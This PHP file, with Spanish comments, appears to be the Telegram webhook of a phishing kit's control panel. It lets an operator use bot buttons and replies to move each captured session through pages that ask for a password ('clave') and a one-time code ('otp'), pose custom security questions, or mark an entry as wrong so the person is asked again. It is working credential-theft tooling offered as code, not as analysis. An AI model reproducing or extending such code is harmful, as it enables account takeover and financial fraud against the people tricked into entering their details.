<?php
require_once __DIR__ . '/config.php';

header('Content-Type: application/json; charset=utf-8');

$raw = @file_get_contents('php://input');
$update = json_decode((string)$raw, true);

if (!is_array($update)) {
    echo json_encode(['ok' => true]);
    exit;
}

$sesiones = cargarSesiones();

// 1) Pulsación de botones en Telegram
if (isset($update['callback_query']) && is_array($update['callback_query'])) {
    $cq = $update['callback_query'];
    $cbId = (string)($cq['id'] ?? '');
    $data = (string)($cq['data'] ?? '');
    $msgIdActual = isset($cq['message']['message_id']) ? (int)$cq['message']['message_id'] : 0;
    $chatIdActual = isset($cq['message']['chat']['id']) ? (string)$cq['message']['chat']['id'] : CHAT_ID;

    $partes = explode('|', $data, 3);
    $prefijo = trim((string)($partes[0] ?? ''));
    $accion = trim((string)($partes[1] ?? ''));
    $sid = limpiarId((string)($partes[2] ?? ''));

    if ($prefijo !== 'act') {
        $accion = $prefijo;
        $sid = limpiarId((string)($partes[1] ?? ''));
    }

    if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
        responderCallbackTelegram($cbId, 'Sesión no encontrada', false);
        echo json_encode(['ok' => true]);
        exit;
    }

    $s =& $sesiones[$sid];
    if ($msgIdActual > 0) {
        $s['message_id'] = $msgIdActual;
    }
    if ($chatIdActual !== '') {
        $s['chat_id'] = $chatIdActual;
    }

    $respuestaBot = 'Acción aplicada';

    switch ($accion) {
        case 'preguntas':
            $s['esperando_preguntas_paso'] = 1;
            $s['destino'] = 'carga';
            $s['error'] = false;
            $s['estado'] = '❓ Responde (Reply) con la Pregunta 1';
            $respuestaBot = 'Responde al mensaje con Pregunta 1';
            break;

        case 'preguntas_err':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'preguntas_err';
            $s['error'] = true;
            $s['estado'] = '⚠️ Respuestas erradas';
            $respuestaBot = 'Marcado preguntas erradas';
            break;

        case 'clave':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'clave';
            $s['error'] = false;
            $s['estado'] = '🔑 Solicitando clave';
            $respuestaBot = 'Enviando a página de clave';
            break;

        case 'clave_err':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'clave_err';
            $s['error'] = true;
            $s['estado'] = '❌ Clave errónea';
            $respuestaBot = 'Marcado clave errónea';
            break;

        case 'otp':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'otp';
            $s['error'] = false;
            $s['estado'] = '📲 Solicitando OTP';
            $respuestaBot = 'Enviando a página OTP';
            break;

        case 'ok':
            $s['esperando_preguntas_paso'] = null;
            $s['destino'] = 'finalizado';
            $s['error'] = false;
            $s['estado'] = '✅ Finalizado / OK';
            $respuestaBot = 'Marcado como finalizado';
            break;

        default:
            $respuestaBot = 'Acción no reconocida';
            break;
    }

    $s['ultimo_cambio'] = time();
    actualizarTarjetaTelegram($sid, $s, false);
    guardarSesiones($sesiones);
    responderCallbackTelegram($cbId, $respuestaBot, false);
    echo json_encode(['ok' => true]);
    exit;
}

// 2) Respuesta (Reply) del operador en Telegram para escribir Pregunta 1 y Pregunta 2
if (isset($update['message']) && is_array($update['message'])) {
    $msg = $update['message'];
    $texto = trim((string)($msg['text'] ?? ''));
    $replyToId = isset($msg['reply_to_message']['message_id']) ? (int)$msg['reply_to_message']['message_id'] : 0;
    $chatIdMsg = isset($msg['chat']['id']) ? (string)$msg['chat']['id'] : CHAT_ID;

    if ($texto !== '' && $replyToId > 0) {
        foreach ($sesiones as $sidKey => &$sItem) {
            if (!is_array($sItem)) {
                continue;
            }
            if ((int)($sItem['message_id'] ?? 0) === $replyToId) {
                $sItem['chat_id'] = $chatIdMsg;

                // Soporta "Pregunta 1 | Pregunta 2" en un solo reply o paso 1 y paso 2 por separado
                if (strpos($texto, '|') !== false) {
                    $partesQ = explode('|', $texto, 2);
                    $sItem['pregunta_1'] = trim($partesQ[0]);
                    $sItem['pregunta_2'] = trim($partesQ[1]);
                    $sItem['esperando_preguntas_paso'] = null;
                    $sItem['destino'] = 'preguntas';
                    $sItem['error'] = false;
                    $sItem['estado'] = '❓ 2 preguntas enviadas al usuario';
                } else {
                    $pasoActual = (int)($sItem['esperando_preguntas_paso'] ?? 0);
                    if ($pasoActual === 2 || (!empty($sItem['pregunta_1']) && empty($sItem['pregunta_2']))) {
                        $sItem['pregunta_2'] = $texto;
                        $sItem['esperando_preguntas_paso'] = null;
                        $sItem['destino'] = 'preguntas';
                        $sItem['error'] = false;
                        $sItem['estado'] = '❓ 2 preguntas enviadas al usuario';
                    } else {
                        $sItem['pregunta_1'] = $texto;
                        $sItem['pregunta_2'] = '-';
                        $sItem['esperando_preguntas_paso'] = 2;
                        $sItem['destino'] = 'carga';
                        $sItem['error'] = false;
                        $sItem['estado'] = '✍️ Pregunta 1 lista — Responde (Reply) con Pregunta 2';
                    }
                }

                $sItem['ultimo_cambio'] = time();
                actualizarTarjetaTelegram($sidKey, $sItem, false);
                guardarSesiones($sesiones);
                break;
            }
        }
        unset($sItem);
    }
}

echo json_encode(['ok' => true]);
